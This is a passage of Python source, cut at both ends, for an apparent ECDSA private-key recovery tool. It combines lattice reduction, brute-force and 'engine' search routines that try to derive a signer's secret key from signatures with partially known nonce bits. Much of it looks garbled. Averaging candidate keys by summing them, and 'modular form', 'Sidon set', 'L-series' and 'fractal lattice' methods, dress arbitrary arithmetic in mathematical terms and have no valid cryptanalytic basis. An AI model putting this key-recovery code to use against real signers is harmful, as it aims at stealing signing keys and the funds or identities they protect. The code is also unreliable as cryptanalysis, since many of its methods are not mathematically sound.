    def weighted_cross_signature_vote(signatures, mask, known_val, N_val, verifier):
        if len(signatures) < 2:
            return None
        all_candidates = {}
        for i in range(len(signatures)):
            for j in range(i+1, len(signatures)):
                s1, s2 = signatures[i], signatures[j]
                delta_z = (s1.z - s2.z) % N_val
                delta_r = (s1.r - s2.r) % N_val
                if delta_r == 0:
                    continue
                try:
                    inv_s1 = pow(s1.s, -1, N_val)
                    inv_s2 = pow(s2.s, -1, N_val)
                    d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
                    for offset in range(0, 100000, 100):
                        for direction in [1, -1]:
                            test = (d_approx + direction * offset) % N_val
                            k1 = (s1.z * inv_s1 + test * s1.r * inv_s1) % N_val
                            k2 = (s2.z * inv_s2 + test * s2.r * inv_s2) % N_val
                            score = bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
                            weight = 1.0 / (1 + score)
                            all_candidates[test] = all_candidates.get(test, 0) + weight
                except Exception:
                    continue
        if not all_candidates:
            return None
        sorted_candidates = sorted(all_candidates.items(), key=lambda x: -x[1])
        for d, _ in sorted_candidates[:100]:
            if verifier.check_key(d, sig=signatures[0], full_k=None):
                return d
        return None

    @staticmethod
    def recursive_cross_validation(signatures, mask, known_val, N_val, depth=3):
        if depth <= 0 or len(signatures) < 2:
            return CrossSignatureFusionEngine.cross_signature_consistency(signatures, mask, known_val, N_val)
        d = CrossSignatureFusionEngine.cross_signature_consistency(signatures, mask, known_val, N_val)
        if d:
            return d
        half = len(signatures) // 2
        d1 = CrossSignatureFusionEngine.recursive_cross_validation(signatures[:half], mask, known_val, N_val, depth-1)
        d2 = CrossSignatureFusionEngine.recursive_cross_validation(signatures[half:], mask, known_val, N_val, depth-1)
        if d1 and d2 and d1 == d2:
            return d1
        return d1 or d2

class StatisticalMultiSignatureFusionEngine:
    @staticmethod
    def solve_multi_signature(solver, cluster, mask, known_val):
        if len(cluster) < 3:
            return None
        methods = [
            CrossSignatureFusionEngine.weighted_cross_signature_vote,
            CrossSignatureFusionEngine.recursive_cross_validation,
            StatisticalMultiSignatureFusionEngine._multi_signature_lattice,
            StatisticalMultiSignatureFusionEngine._multi_signature_average,
            StatisticalMultiSignatureFusionEngine._multi_signature_median,
        ]
        for method in methods:
            try:
                if method == CrossSignatureFusionEngine.weighted_cross_signature_vote:
                    result = method(cluster, mask, known_val, N, solver.verifier)
                elif method == CrossSignatureFusionEngine.recursive_cross_validation:
                    result = method(cluster, mask, known_val, N)
                else:
                    result = method(solver, cluster, mask, known_val)
                if result:
                    d_cand = result % N
                    if solver.verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                        return d_cand
            except Exception:
                continue
        return None

    @staticmethod
    def _multi_signature_lattice(solver, cluster, mask, known_val):
        if len(cluster) < 3:
            return None
        dim = min(len(cluster) + 1, 246)
        bound = 2 ** (256 - bin(mask).count('1'))
        scale = int(bound * 4)
        M = IntegerMatrix(dim, dim)
        M[0, 0] = int(N * scale)
        for i in range(1, min(len(cluster), dim)):
            s1 = cluster[i-1]
            s2 = cluster[i % len(cluster)]
            delta_z = (s1.z - s2.z) % N
            delta_r = (s1.r - s2.r) % N
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
        LLL.reduction(M)
        for i in range(min(dim, 30)):
            d_cand = abs(int(M[i, 1])) % N
            if 0 < d_cand < N:
                return d_cand
        return None

    @staticmethod
    def _multi_signature_average(solver, cluster, mask, known_val):
        d_values = []
        for i in range(len(cluster)):
            for j in range(i+1, len(cluster)):
                s1, s2 = cluster[i], cluster[j]
                delta_z = (s1.z - s2.z) % N
                delta_r = (s1.r - s2.r) % N
                if delta_r != 0:
                    try:
                        d = (delta_z * pow(delta_r, -1, N)) % N
                        d_values.append(d)
                    except Exception:
                        continue
        if not d_values:
            return None
        avg = sum(d_values) % N
        return avg

    @staticmethod
    def _multi_signature_median(solver, cluster, mask, known_val):
        d_values = []
        for i in range(len(cluster)):
            for j in range(i+1, len(cluster)):
                s1, s2 = cluster[i], cluster[j]
                delta_z = (s1.z - s2.z) % N
                delta_r = (s1.r - s2.r) % N
                if delta_r != 0:
                    try:
                        d = (delta_z * pow(delta_r, -1, N)) % N
                        d_values.append(d)
                    except Exception:
                        continue
        if not d_values:
            return None
        d_values.sort()
        median = d_values[len(d_values) // 2]
        return median

class AdvancedLatticePreconditioner:
    @staticmethod
    def gram_schmidt_orthogonalization(M, dim):
        G = GSO.Mat(M); G.update_gso()
        ortho_quality = 0.0
        for i in range(min(dim, M.nrows)):
            for j in range(i):
                mu = abs(G.get_mu(i, j))
                if mu > 0.5:
                    q = round(mu)
                    for c in range(M.ncols):
                        M[i, c] = int(M[i, c]) - q * int(M[j, c])
            row_norm = sum(int(M[i, c])**2 for c in range(M.ncols))
            if row_norm > 0:
                gso_norm = G.get_r(i, i)
                ortho_quality += float(gso_norm) / float(row_norm)
        return ortho_quality / max(dim, 1)

    @staticmethod
    def size_reduction(M, dim, max_passes=10):
        G = GSO.Mat(M); G.update_gso()
        for _ in range(max_passes):
            changed = False
            for i in range(min(dim, M.nrows)):
                for j in range(i):
                    mu = G.get_mu(i, j)
                    if abs(mu) > 0.5:
                        q = round(mu)
                        for c in range(M.ncols):
                            M[i, c] = int(M[i, c]) - q * int(M[j, c])
                        changed = True
                if changed:
                    G = GSO.Mat(M); G.update_gso()
            if not changed:
                break
        return M

    @staticmethod
    def basis_permutation(M, dim):
        norms = []
        for i in range(min(dim, M.nrows)):
            norm_sq = sum(int(M[i, c])**2 for c in range(M.ncols))
            norms.append((norm_sq, i))
        norms.sort()
        M_new = IntegerMatrix(M.nrows, M.ncols)
        for new_idx, (_, old_idx) in enumerate(norms):
            for c in range(M.ncols):
                M_new[new_idx, c] = int(M[old_idx, c])
        for i in range(min(dim, M.nrows)):
            for c in range(M.ncols):
                M[i, c] = int(M_new[i, c])
        return M

    @staticmethod
    def deep_insertion_precondition(M, dim, max_depth=5):
        for depth in range(2, max_depth + 1):
            for i in range(min(dim, M.nrows) - depth):
                sub_M = IntegerMatrix(depth, M.ncols)
                for r in range(depth):
                    for c in range(M.ncols):
                        sub_M[r, c] = int(M[i + r, c])
                try:
                    LLL.reduction(sub_M)
                    for r in range(depth):
                        for c in range(M.ncols):
                            M[i + r, c] = int(sub_M[r, c])
                except Exception:
                    continue
        return M

# Note: LatticeQualityMetrics is already defined earlier.

class AdditionalLatticeConstructors:
    @staticmethod
    def build_dwt_ecdsa_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        haar_size = 2
        while haar_size < dim:
            for i in range(0, dim - haar_size + 1, haar_size):
                for j in range(haar_size):
                    idx = i + j
                    if idx > 0 and idx < dim:
                        M[idx, 0] = int(delta_r * scale)
                        M[idx, idx] = int(bound)
                        if j < haar_size // 2:
                            pair_idx = i + j + haar_size // 2
                            if pair_idx < dim:
                                M[idx, pair_idx] = int(delta_z * scale)
                        else:
                            pair_idx = i + j - haar_size // 2
                            if pair_idx > 0 and pair_idx < dim:
                                M[idx, pair_idx] = int(-delta_z * scale)
            haar_size *= 2
        return M

    @staticmethod
    def build_wavelet_ecdsa_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for level in range(1, min(dim, 8)):
            step = 2 ** level
            for i in range(0, dim - step, step):
                for j in range(step // 2):
                    idx = i + j
                    if idx > 0 and idx < dim:
                        M[idx, 0] = int(delta_r * scale)
                        M[idx, idx] = int(bound)
                        detail_idx = i + j + step // 2
                        if detail_idx < dim:
                            M[idx, detail_idx] = int(delta_z * scale * level)
        return M

    @staticmethod
    def build_permutation_ecdsa_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math, random
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        random.seed(42)
        perm = list(range(1, dim))
        random.shuffle(perm)
        perm = [0] + perm
        inv_perm = [0] * dim
        for i, p in enumerate(perm):
            inv_perm[p] = i
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            if inv_perm[i] > 0 and inv_perm[i] < dim and inv_perm[i] != i:
                M[i, inv_perm[i]] = int(delta_z * scale)
        return M

    @staticmethod
    def build_randomized_ecdsa_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound, seed=42):
        import math, random
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        random.seed(seed)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            connections = random.sample(range(1, dim), min(dim // 10, 20))
            for j in connections:
                if j != i:
                    M[i, j] = int(delta_z * scale * random.randint(1, 10))
        return M

    @staticmethod
    def build_fractal_ecdsa_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            level = 0
            temp = i
            while temp > 0 and level < 8:
                temp //= 2
                if temp > 0 and temp < dim and temp != i:
                    M[i, temp] = int(delta_z * scale * (level + 1))
                level += 1
        return M

class EntropyBasedSearchEngine:
    @staticmethod
    def max_entropy_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, max_iter=100000):
        import math, random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        center = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def entropy_score(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            m1 = bin((k1 & mask) ^ known_val).count('1')
            m2 = bin((k2 & mask) ^ known_val).count('1')
            matches = m1 + m2
            total_bits = 2 * bin(mask).count('1')
            if matches == 0 or matches == total_bits:
                return 0.0
            p = matches / total_bits
            entropy = -p * math.log2(p) - (1-p) * math.log2(1-p)
            return entropy
        best_d = center
        best_entropy = entropy_score(center)
        for radius in [N_val // 10000, N_val // 1000, N_val // 100, N_val // 10]:
            for _ in range(max_iter // 4):
                offset = random.randint(-radius, radius)
                test = (center + offset) % N_val
                score = entropy_score(test)
                if score > best_entropy:
                    best_entropy = score
                    best_d = test
                    if best_entropy > 0.9:
                        if verifier.check_key(best_d, sig=cluster[0], full_k=None):
                            return best_d
        if verifier.check_key(best_d, sig=cluster[0], full_k=None):
            return best_d
        return None

    @staticmethod
    def information_gain_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, samples=50000):
        import math, random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        center = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        known_bits = bin(mask).count('1')
        def info_gain(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            matches = 2 * known_bits - bin((k1 & mask) ^ known_val).count('1') - bin((k2 & mask) ^ known_val).count('1')
            return matches
        best_d = center
        best_gain = info_gain(center)
        for _ in range(samples):
            radius = N_val // max(100, _ // 500 + 1)
            test = (center + random.randint(-radius, radius)) % N_val
            gain = info_gain(test)
            if gain > best_gain:
                best_gain = gain
                best_d = test
                if best_gain >= 2 * known_bits - 2:
                    if verifier.check_key(best_d, sig=cluster[0], full_k=None):
                        return best_d
        if best_gain >= 2 * known_bits - 10:
            if verifier.check_key(best_d, sig=cluster[0], full_k=None):
                return best_d
        return None

    @staticmethod
    def minimax_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, depth=5):
        import math, random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        center = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def evaluate(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
        current = center
        for _ in range(depth):
            branches = []
            for step in [N_val // 1000, N_val // 10000, N_val // 100000]:
                for direction in [-1, 1]:
                    test = (current + direction * step) % N_val
                    branches.append((test, evaluate(test)))
            if not branches:
                break
            branches.sort(key=lambda x: x[1])
            current = branches[0][0]
            if branches[0][1] == 0:
                if verifier.check_key(current, sig=cluster[0], full_k=None):
                    return current
        if evaluate(current) < 10:
            if verifier.check_key(current, sig=cluster[0], full_k=None):
                return current
        return None

class AlgebraicNumberTheoryEngine:
    @staticmethod
    def algebraic_relation_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, max_degree=5):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        candidates = [d_approx]
        for a in range(-50, 51):
            for b in range(1, 51):
                try:
                    inv_b = pow(b, -1, N_val)
                    d = ((a * delta_r + inv_b * delta_z) * inv_b) % N_val
                    if 0 < d < N_val:
                        candidates.append(d)
                except Exception:
                    continue
        for deg in range(2, max_degree + 1):
            for coeff in range(1, 10):
                try:
                    d = (coeff * pow(d_approx, deg, N_val)) % N_val
                    if 0 < d < N_val:
                        candidates.append(d)
                except Exception:
                    continue
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def class_number_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        candidates = [d_approx]
        discriminants = [d_approx**2 - 4*N_val, d_approx**2 + 4*N_val, (2*d_approx)**2 - 4*N_val]
        for D in discriminants:
            D_mod = D % N_val
            if D_mod > 0:
                try:
                    sqrt_D = pow(D_mod, (N_val + 1) // 4, N_val) if N_val % 4 == 3 else int(D_mod ** 0.5)
                    d1 = (d_approx + sqrt_D) % N_val
                    d2 = (d_approx - sqrt_D) % N_val
                    candidates.extend([d1, d2])
                except Exception:
                    continue
        return list(set(c for c in candidates if 0 < c < N_val))

class RepresentationTheoryEngine:
    @staticmethod
    def character_sum_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        import math, random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        best_d = d_approx
        best_score = float('inf')
        for p in [3, 5, 7, 11, 13, 17, 19, 23, 29, 31, 37, 41, 43, 47, 53, 59, 61, 67, 71, 73, 79, 83, 89, 97, 101, 103, 107, 109, 113]:
            if p >= N_val:
                continue
            for d_test in [d_approx % p, (d_approx + p) % N_val, (d_approx - p) % N_val]:
                score = 0
                for i in range(1, min(p, 20)):
                    char_val = sum(math.cos(2 * math.pi * j * d_test / p) for j in range(i))
                    score += abs(char_val)
                if score < best_score:
                    best_score = score
                    best_d = d_test
        return best_d if best_score < float('inf') else None

    @staticmethod
    def orbit_computation(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        orbit = set()
        current = d_approx
        for _ in range(1000):
            orbit.add(current)
            generators = [delta_r % N_val, delta_z % N_val, (delta_r + delta_z) % N_val, (delta_r * delta_z) % N_val]
            for g in generators:
                orbit.add((current + g) % N_val)
                orbit.add((current - g) % N_val)
                try:
                    orbit.add((current * pow(g, -1, N_val)) % N_val)
                except Exception:
                    continue
            current = (current + delta_r) % N_val
            if len(orbit) > 500:
                break
        return list(orbit)

class AdditiveCombinatoricsEngine:
    @staticmethod
    def sumset_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, max_size=100):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        A = set([d_approx])
        for i in range(1, max_size):
            A.add((d_approx + i * delta_r) % N_val)
            A.add((d_approx + i * delta_z) % N_val)
            A.add((d_approx - i * delta_r) % N_val)
            A.add((d_approx - i * delta_z) % N_val)
        sumset = set()
        for a in list(A)[:50]:
            for b in list(A)[:50]:
                sumset.add((a + b) % N_val)
                sumset.add((a - b) % N_val)
        return list(sumset)

    @staticmethod
    def freiman_homomorphism(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        A = [d_approx]
        for i in range(1, 20):
            A.extend([
                (d_approx + i * delta_r) % N_val,
                (d_approx + i * delta_z) % N_val,
                (d_approx + i * (delta_r + delta_z)) % N_val,
            ])
        homomorphism = {}
        for idx, a in enumerate(A):
            homomorphism[a] = idx
        return homomorphism

    @staticmethod
    def sidon_set_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        sidon = []
        for i in range(1, 50):
            val = (d_approx + i * delta_r + (i * i) * delta_z) % N_val
            sidon.append(val)
        return sidon

class CombinatorialSearchEngine:
    @staticmethod
    def meet_in_the_middle(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, bits=16):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        table = {}
        half = bits // 2
        for low in range(1 << half):
            d_low = (d_approx + low) % N_val
            k1 = (z1 * inv_s1 + d_low * r1 * inv_s1) % N_val
            key = (k1 & mask) ^ known_val
            table[key] = low
        for high in range(1 << half):
            d_high = (d_approx + (high << half)) % N_val
            k2 = (z2 * inv_s2 + d_high * r2 * inv_s2) % N_val
            target = (k2 & mask) ^ known_val
            if target in table:
                combined = (table[target] | (high << half)) % N_val
                test_d = (d_approx + combined) % N_val
                if verifier.check_key(test_d, sig=cluster[0], full_k=None):
                    return test_d
        return None

    @staticmethod
    def birthday_paradox_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, table_size=100000):
        import random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        table = {}
        for _ in range(table_size):
            offset = random.randint(0, N_val // 1000)
            d1 = (d_approx + offset) % N_val
            k1 = (z1 * inv_s1 + d1 * r1 * inv_s1) % N_val
            key = bin((k1 & mask) ^ known_val).count('1')
            if key not in table:
                table[key] = d1
        for _ in range(table_size):
            offset = random.randint(0, N_val // 1000)
            d2 = (d_approx + offset) % N_val
            k2 = (z2 * inv_s2 + d2 * r2 * inv_s2) % N_val
            target = bin((k2 & mask) ^ known_val).count('1')
            if target in table:
                test_d = table[target]
                if verifier.check_key(test_d, sig=cluster[0], full_k=None):
                    return test_d
        return None

    @staticmethod
    def walsh_hadamard_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        n = 8
        size = 1 << n
        wh_transform = [0.0] * size
        for i in range(size):
            wh_transform[i] = float((d_approx + i) % N_val) / N_val
        step = 1
        while step < size:
            for i in range(0, size, step * 2):
                for j in range(step):
                    u = wh_transform[i + j]
                    v = wh_transform[i + j + step]
                    wh_transform[i + j] = u + v
                    wh_transform[i + j + step] = u - v
            step *= 2
        max_idx = max(range(size), key=lambda i: abs(wh_transform[i]))
        candidate = (d_approx + max_idx) % N_val
        if verifier.check_key(candidate, sig=cluster[0], full_k=None):
            return candidate
        return None

class AdvancedNumberTheoryEngine:
    @staticmethod
    def p_adic_expansion(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, prime=2, precision=50):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        expansion = []
        current = d_approx
        for i in range(precision):
            digit = current % prime
            expansion.append(digit)
            current = (current - digit) // prime
        reconstructed = 0
        for i, digit in enumerate(expansion):
            reconstructed += digit * (prime ** i)
        candidates = [reconstructed % N_val]
        for error_pos in range(min(precision, 20)):
            for error_val in range(1, prime):
                modified = list(expansion)
                modified[error_pos] = (modified[error_pos] + error_val) % prime
                rec = sum(d * (prime ** i) for i, d in enumerate(modified))
                candidates.append(rec % N_val)
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def l_series_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        best_d = d_approx
        best_score = float('inf')
        for s in [2, 3, 4, 5]:
            l_val = sum(1.0 / (n ** s) for n in range(1, 100) if n % 2 == 1)
            adjusted = int(d_approx * l_val) % N_val
            inv_s1 = pow(s1, -1, N_val)
            inv_s2 = pow(s2, -1, N_val)
            k1 = (z1 * inv_s1 + adjusted * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + adjusted * r2 * inv_s2) % N_val
            score = bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
            if score < best_score:
                best_score = score
                best_d = adjusted
        return best_d

    @staticmethod
    def quadratic_reciprocity_hints(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        candidates = []
        for p in [3, 5, 7, 11, 13, 17, 19, 23, 29, 31, 37, 41, 43, 47, 53, 59, 61, 67, 71, 73, 79, 83, 89, 97]:
            if p >= N_val:
                continue
            d_mod = d_approx % p
            legendre = pow(d_mod, (p - 1) // 2, p) if d_mod > 0 else 0
            if legendre == 1:
                try:
                    sqrt_d = pow(d_mod, (p + 1) // 4, p) if p % 4 == 3 else None
                    if sqrt_d is not None:
                        full_sqrt = sqrt_d * (N_val // p) + d_approx % (N_val // p)
                        candidates.append(full_sqrt % N_val)
                except Exception:
                    continue
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def modular_form_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        tau_values = []
        for q_exp in range(1, 20):
            q = math.exp(-2 * math.pi * q_exp)
            tau_approx = q - 24 * (q ** 2) + 252 * (q ** 3) - 1472 * (q ** 4)
            scaled = int(d_approx * abs(tau_approx)) % N_val
            tau_values.append(scaled)
        return list(set(c for c in tau_values if 0 < c < N_val))

class AdvancedDiophantineEngine:
    @staticmethod
    def multidimensional_continued_fraction(targets, max_terms=100):
        import math
        dim = len(targets)
        terms = []
        remainders = [float(t) for t in targets]
        for _ in range(max_terms):
            a_vec = [int(r) for r in remainders]
            terms.append(a_vec)
            remainders = [1.0 / (r - a) if r != a else 0.0 for r, a in zip(remainders, a_vec)]
            if all(abs(r) < 1e-15 for r in remainders):
                break
        convergents = []
        p_prev, p_curr = [0]*dim, [1]*dim
        q_prev, q_curr = 1, 0
        for a_vec in terms:
            p_new = [a * pc + pp for a, pc, pp in zip(a_vec, p_curr, p_prev)]
            q_new = sum(a_vec) * q_curr + q_prev
            if q_new > 0:
                convergents.append((p_new, q_new))
            p_prev, p_curr = p_curr, p_new
            q_prev, q_curr = q_curr, q_new
        return convergents

    @staticmethod
    def padic_diophantine(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, p=2, n_terms=20):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        expansion = []
        current = d_approx
        for _ in range(n_terms):
            digit = current % p
            expansion.append(digit)
            current = (current - digit) // p
        convergents = []
        for k in range(1, len(expansion) + 1):
            partial = sum(expansion[i] * (p ** i) for i in range(k))
            convergents.append(partial)
        return convergents

    @staticmethod
    def simul_approximation_lattice(targets, Q, dim):
        import math
        M = IntegerMatrix(dim, dim)
        M[0, 0] = 1
        for i in range(len(targets)):
            M[0, i + 1] = int(targets[i] * Q)
        for i in range(dim - 1):
            M[i + 1, i + 1] = Q
        LLL.reduction(M)
        q = abs(int(M[0, 0]))
        if q == 0:
            q = 1
        approximations = []
        for i in range(len(targets)):
            p_i = int(M[0, i + 1])
            approximations.append((q, p_i))
        return approximations

    @staticmethod
    def khinchine_constant_check(targets):
        import math
        product = 1.0
        for t in targets:
            if t > 0:
                product *= t
        n = len(targets)
        khinchine = 2.685452001065306
        ratio = (product ** (1.0 / n)) / khinchine if n > 0 else 0
        return ratio

class GraphBasedLatticeEngine:
    @staticmethod
    def build_path_graph_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            if i > 1:
                M[i, i-1] = int(delta_z * scale)
        return M

    @staticmethod
    def build_cycle_graph_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            if i > 1:
                M[i, i-1] = int(delta_z * scale)
        M[1, dim-1] = int(delta_z * scale)
        return M

    @staticmethod
    def build_wheel_graph_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        hub = 1
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            M[i, hub] = int(delta_z * scale)
        return M

    @staticmethod
    def build_grid_graph_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        grid_size = int(math.sqrt(dim))
        for i in range(1, dim):
            row = i // grid_size
            col = i % grid_size
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            right = i + 1 if col + 1 < grid_size else i - grid_size + 1
            if right > 0 and right < dim and right != i:
                M[i, right] = int(delta_z * scale)
            down = i + grid_size if row + 1 < grid_size else i - (grid_size - 1) * grid_size
            if down > 0 and down < dim and down != i:
                M[i, down] = int(delta_r * scale)
        return M

    @staticmethod
    def build_hypercube_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound):
        import math
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        n_dims = int(math.log2(dim)) if dim > 1 else 1
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            for d in range(n_dims):
                neighbor = i ^ (1 << d)
                if neighbor > 0 and neighbor < dim and neighbor != i:
                    M[i, neighbor] = int(delta_z * scale)
        return M

    @staticmethod
    def build_random_graph_lattice(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, dim, bound, p_edge=0.2, seed=42):
        import random
        M = IntegerMatrix(dim, dim)
        scale = int(bound * 4)
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        M[0, 0] = int(N_val * scale)
        random.seed(seed)
        for i in range(1, dim):
            M[i, 0] = int(delta_r * scale)
            M[i, i] = int(bound)
            for j in range(1, dim):
